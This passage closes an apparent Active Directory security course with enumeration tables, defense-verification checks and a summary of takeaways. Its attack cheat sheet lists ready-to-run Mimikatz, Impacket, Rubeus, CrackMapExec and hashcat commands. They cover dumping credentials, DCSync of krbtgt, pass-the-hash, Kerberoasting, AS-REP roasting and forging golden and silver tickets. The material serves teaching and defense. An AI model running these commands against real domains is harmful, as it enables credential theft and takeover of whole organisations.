  │ Recently created users     │ Get-ADUser -Filter * -Properties   │
  │                            │   WhenCreated | Sort WhenCreated   │
  │ Password never expires     │ Get-ADUser -Filter                 │
  │                            │   {PasswordNeverExpires -eq $true} │
  │ Disabled accounts          │ Search-ADAccount -AccountDisabled  │
  │ Locked accounts            │ Search-ADAccount -LockedOut        │
  └───────────────────────────────────────────────────────────────────┘

  COMPUTER ENUMERATION:
  ┌───────────────────────────────────────────────────────────────────┐
  │ All computers              │ Get-ADComputer -Filter *            │
  │ Domain Controllers         │ Get-ADComputer -Filter              │
  │                            │   {PrimaryGroupID -eq 516}         │
  │ Servers                    │ Get-ADComputer -Filter              │
  │                            │   {OperatingSystem -like "*Server*"}│
  │ Old OS (unpatched)         │ Get-ADComputer -Filter              │
  │                            │   {OperatingSystem -like "*2008*"} │
  └───────────────────────────────────────────────────────────────────┘

  GROUP ENUMERATION:
  ┌───────────────────────────────────────────────────────────────────┐
  │ All groups                 │ Get-ADGroup -Filter *               │
  │ Group members (recursive)  │ Get-ADGroupMember "GROUP" -Recursive│
  │ User's group memberships   │ Get-ADUser USER -Properties        │
  │                            │   MemberOf | Select MemberOf       │
  │ Groups with admin rights   │ Check: Domain Admins, Backup       │
  │                            │   Operators, Server Operators,      │
  │                            │   Account Operators, DnsAdmins     │
  └───────────────────────────────────────────────────────────────────┘

  PERMISSION ENUMERATION:
  ┌───────────────────────────────────────────────────────────────────┐
  │ Who can DCSync?            │ Get-ACL "AD:\DC=corp,DC=com" |     │
  │                            │   Select Access | Where            │
  │                            │   ObjectType matches replication   │
  │ Who can modify SPNs?       │ Check GenericAll, GenericWrite,    │
  │ (Targeted Kerberoasting)   │   WriteSPN on user objects         │
  │ ACL on user object         │ (Get-ACL "AD:\CN=user,DC=corp").   │
  │                            │   Access                           │
  └───────────────────────────────────────────────────────────────────┘
```

## 28.2 AD Attack Execution Cheat Sheet

```
AD ATTACK EXECUTION — QUICK REFERENCE CHEAT SHEET:

  ═══════════════════════════════════════════════════════════════
  CREDENTIAL EXTRACTION (Mimikatz — requires local admin)
  ═══════════════════════════════════════════════════════════════

    Enable debug privileges:
      privilege::debug

    Dump all creds from LSASS:
      sekurlsa::logonpasswords

    Dump Kerberos encryption keys:
      sekurlsa::ekeys

    Export Kerberos tickets:
      sekurlsa::tickets /export

    Dump SAM (local accounts):
      lsadump::sam

    Dump LSA secrets:
      lsadump::secrets

    DCSync (remote, needs Replicating Directory Changes):
      lsadump::dcsync /domain:corp.com /user:krbtgt
      lsadump::dcsync /domain:corp.com /all /csv

  ═══════════════════════════════════════════════════════════════
  PASS-THE-HASH (Mimikatz / Impacket)
  ═══════════════════════════════════════════════════════════════

    Mimikatz:
      sekurlsa::pth /user:admin /domain:corp.com
        /ntlm:HASH_HERE /run:cmd.exe

    Impacket (PSExec-style):
      psexec.py -hashes :NTLM_HASH corp.com/admin@TARGET
      wmiexec.py -hashes :NTLM_HASH corp.com/admin@TARGET
      smbexec.py -hashes :NTLM_HASH corp.com/admin@TARGET

    CrackMapExec:
      cme smb TARGET -u admin -H NTLM_HASH
      cme smb TARGET -u admin -H NTLM_HASH -x "whoami"

    Evil-WinRM:
      evil-winrm -i TARGET -u admin -H NTLM_HASH

  ═══════════════════════════════════════════════════════════════
  OVERPASS-THE-HASH (Hash → Kerberos TGT)
  ═══════════════════════════════════════════════════════════════

    Mimikatz:
      sekurlsa::pth /user:admin /domain:corp.com
        /ntlm:HASH /run:powershell.exe

    Rubeus:
      Rubeus.exe asktgt /user:admin
        /rc4:NTLM_HASH /ptt

    Impacket:
      getTGT.py corp.com/admin -hashes :NTLM_HASH
      export KRB5CCNAME=admin.ccache
      psexec.py corp.com/admin@TARGET -k -no-pass

  ═══════════════════════════════════════════════════════════════
  KERBEROASTING (Any domain user → service account password)
  ═══════════════════════════════════════════════════════════════

    Find targets:
      GetUserSPNs.py corp.com/user:pass -dc-ip DC_IP

    Extract and crack:
      GetUserSPNs.py corp.com/user:pass -dc-ip DC_IP
        -request -outputfile kerb_hashes.txt
      hashcat -m 13100 kerb_hashes.txt wordlist.txt

    Rubeus:
      Rubeus.exe kerberoast /outfile:hashes.txt
      Rubeus.exe kerberoast /user:svc_sql /format:hashcat

  ═══════════════════════════════════════════════════════════════
  AS-REP ROASTING (Pre-auth disabled accounts)
  ═══════════════════════════════════════════════════════════════

    Find targets:
      GetNPUsers.py corp.com/user -dc-ip DC_IP

    Extract and crack:
      GetNPUsers.py corp.com/ -usersfile users.txt
        -format hashcat -outputfile asrep.txt -dc-ip DC_IP
      hashcat -m 18200 asrep.txt wordlist.txt

    Rubeus:
      Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

  ═══════════════════════════════════════════════════════════════
  GOLDEN TICKET (krbtgt hash → forge ANY TGT)
  ═══════════════════════════════════════════════════════════════

    Get krbtgt hash:
      lsadump::dcsync /domain:corp.com /user:krbtgt

    Forge ticket:
      kerberos::golden /user:Administrator
        /domain:corp.com
        /sid:S-1-5-21-XXXXX
        /krbtgt:KRBTGT_HASH
        /id:500 /groups:512,519,518,520
        /ptt

    Impacket:
      ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-XXX
        -domain corp.com Administrator
      export KRB5CCNAME=Administrator.ccache

  ═══════════════════════════════════════════════════════════════
  SILVER TICKET (service hash → forge service ticket)
  ═══════════════════════════════════════════════════════════════

    Forge ticket:
      kerberos::golden /user:Administrator
        /domain:corp.com
        /sid:S-1-5-21-XXXXX
        /target:server.corp.com
        /service:CIFS
        /rc4:SERVICE_HASH
        /ptt

  ═══════════════════════════════════════════════════════════════
  PASS-THE-TICKET (steal and inject existing ticket)
  ═══════════════════════════════════════════════════════════════

    Export tickets:
      sekurlsa::tickets /export
    
    Inject ticket:
      kerberos::ptt ticket.kirbi

    Rubeus:
      Rubeus.exe dump
      Rubeus.exe ptt /ticket:BASE64_TICKET

    Verify:
      klist
      dir \\server\share
```

## 28.3 Defense Verification Cheat Sheet

```
DEFENSE VERIFICATION — HOW TO CONFIRM PROTECTIONS ARE ACTIVE:

  CHECK CREDENTIAL GUARD:
  ─────────────────────────
    PowerShell:
      Get-CimInstance -ClassName Win32_DeviceGuard
        -Namespace root\Microsoft\Windows\DeviceGuard
    Look for: SecurityServicesRunning includes "1" (Credential Guard)

    Registry:
      HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard
      EnableVirtualizationBasedSecurity = 1
      RequirePlatformSecurityFeatures = 1 or 3

  CHECK LSA PROTECTION (RunAsPPL):
  ────────────────────────────────
    Registry:
      HKLM\SYSTEM\CurrentControlSet\Control\Lsa
      RunAsPPL = 1

    Process Explorer: lsass.exe should show "PPL" protection.

  CHECK WDigest STATUS:
  ──────────────────────
    Registry:
      HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest
      UseLogonCredential should be 0 (or not exist = disabled)

    If value is 1: PLAINTEXT passwords are being cached!

  CHECK PRE-AUTH STATUS (find AS-REP Roast targets):
  ──────────────────────────────────────────────────
    PowerShell:
      Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}
        -Properties DoesNotRequirePreAuth

    Result should be EMPTY. Any results = vulnerable accounts.

  CHECK KERBEROAST TARGETS (accounts with SPNs):
  ───────────────────────────────────────────────
    PowerShell:
      Get-ADUser -Filter {ServicePrincipalName -ne "$null"}
        -Properties ServicePrincipalName, PasswordLastSet

    Review: Are passwords old? Are they using gMSAs?

  CHECK NTLM RESTRICTION:
  ────────────────────────
    GPO: Computer Configuration → Windows Settings →
         Security Settings → Local Policies →
         Security Options →
         "Network Security: Restrict NTLM"

    Values: Audit first → then deny as appropriate.

  CHECK PROTECTED USERS GROUP:
  ────────────────────────────
    PowerShell:
      Get-ADGroupMember "Protected Users"

    All privileged accounts should be members.

  CHECK REPLICATION PERMISSIONS (DCSync risk):
  ────────────────────────────────────────────
    PowerShell:
      (Get-ACL "AD:\DC=corp,DC=com").Access |
        Where-Object {$_.ObjectType -eq
        "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2" -or
        $_.ObjectType -eq
        "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"} |
        Select IdentityReference

    Only Domain Controllers and authorized accounts
    should have these permissions.

  CHECK KERBEROS ENCRYPTION:
  ──────────────────────────
    GPO: Computer Configuration → Windows Settings →
         Security Settings → Local Policies →
         Security Options →
         "Network Security: Configure encryption types
          allowed for Kerberos"

    Recommended: AES128 + AES256 only (disable RC4, DES).

  CHECK krbtgt PASSWORD AGE:
  ──────────────────────────
    PowerShell:
      Get-ADUser krbtgt -Properties PasswordLastSet |
        Select PasswordLastSet

    If older than 180 days: RESET IT (twice, 10h gap).
```

---

# 29. Conclusion — Your AD Security Journey

```
CONGRATULATIONS — COURSE COMPLETE:

  You have completed the Active Directory Security Fundamentals
  course. You now understand the FULL spectrum of AD security —
  from foundational concepts to advanced attacks and defenses.

  ╔══════════════════════════════════════════════════════════════════╗
  ║                                                                 ║
  ║  TOPICS MASTERED:                                               ║
  ║                                                                 ║
  ║  FOUNDATIONS:                                                    ║
  ║  ✅ Active Directory — Architecture, objects, components        ║
  ║  ✅ Domain — Boundaries, OUs, trusts, forests                  ║
  ║  ✅ Domain Controller — FSMO roles, replication, RODC          ║
  ║  ✅ NTDS.dit — The AD database, extraction, protection        ║
  ║                                                                 ║
  ║  AUTHENTICATION:                                                ║
  ║  ✅ NTLM — Challenge-response, v1 vs v2, weaknesses           ║
  ║  ✅ Kerberos — Complete 6-step flow, encryption types          ║
  ║  ✅ KDC — Key Distribution Center, AS + TGS services          ║
  ║  ✅ AS — Authentication Service, pre-authentication            ║
  ║  ✅ TGT — Ticket Granting Ticket, SSO, lifetime               ║
  ║  ✅ TGS — Ticket Granting Service, SPNs, service tickets      ║
  ║  ✅ AS-REP — Authentication Server Response                    ║
  ║                                                                 ║
  ║  ATTACKS:                                                       ║
  ║  ✅ Pass-The-Hash (PTH) — NTLM hash lateral movement          ║
  ║  ✅ OverPass-The-Hash (OPTH) — Hash to Kerberos TGT           ║
  ║  ✅ Pass-The-Ticket (PTT) — Steal and inject tickets           ║
  ║  ✅ AS-REP Roasting — Crack pre-auth disabled accounts        ║
  ║  ✅ Kerberoasting — Crack service ticket passwords             ║
  ║  ✅ Golden Ticket — Forge TGTs with krbtgt hash               ║
  ║  ✅ Silver Ticket — Forge service tickets                      ║
  ║                                                                 ║
  ║  TOOLS:                                                         ║
  ║  ✅ Mimikatz — Complete module reference and defenses          ║
  ║                                                                 ║
  ║  DEFENSE:                                                       ║
  ║  ✅ Tiered administration model                                ║
  ║  ✅ Credential Guard, LSA Protection, Protected Users          ║
  ║  ✅ gMSAs, LAPS, AES enforcement                              ║
  ║  ✅ Detection with Event IDs and SIEM                          ║
  ║  ✅ Honeypot accounts for attacker detection                   ║
  ║  ✅ Complete AD hardening checklist                             ║
  ║                                                                 ║
  ╠══════════════════════════════════════════════════════════════════╣
  ║                                                                 ║
  ║  KEY TAKEAWAYS:                                                 ║
  ║                                                                 ║
  ║  1. Active Directory is the BACKBONE of enterprise identity.   ║
  ║     Compromising AD = compromising the ENTIRE organization.    ║
  ║                                                                 ║
  ║  2. NTLM is LEGACY. Kerberos is CURRENT but not PERFECT.      ║
  ║     Both protocols have critical attack vectors.                ║
  ║                                                                 ║
  ║  3. The krbtgt hash is the SINGLE MOST IMPORTANT SECRET       ║
  ║     in the domain. Protect it. Rotate it. Monitor it.          ║
  ║                                                                 ║
  ║  4. NTDS.dit contains EVERYTHING. Physical and logical         ║
  ║     protection of Domain Controllers is paramount.              ║
  ║                                                                 ║
  ║  5. Credential Guard is the SINGLE MOST EFFECTIVE defense      ║
  ║     against credential theft attacks. Deploy it everywhere.    ║
  ║                                                                 ║
  ║  6. gMSAs eliminate Kerberoasting. Deploy them for all         ║
  ║     service accounts.                                           ║
  ║                                                                 ║
  ║  7. Defense is a PROCESS, not a project.                        ║
  ║     Monitor. Audit. Test. Repeat.                               ║
  ║                                                                 ║
  ║  "The attacker only needs to succeed ONCE.                     ║
  ║   The defender must succeed EVERY TIME."                        ║
  ║                                                                 ║
  ╚══════════════════════════════════════════════════════════════════╝
```

---

*END OF DOCUMENT — ACTIVE DIRECTORY SECURITY FUNDAMENTALS*
*All 19 topics from AD.txt covered — Zero to Hero — Complete.*

---
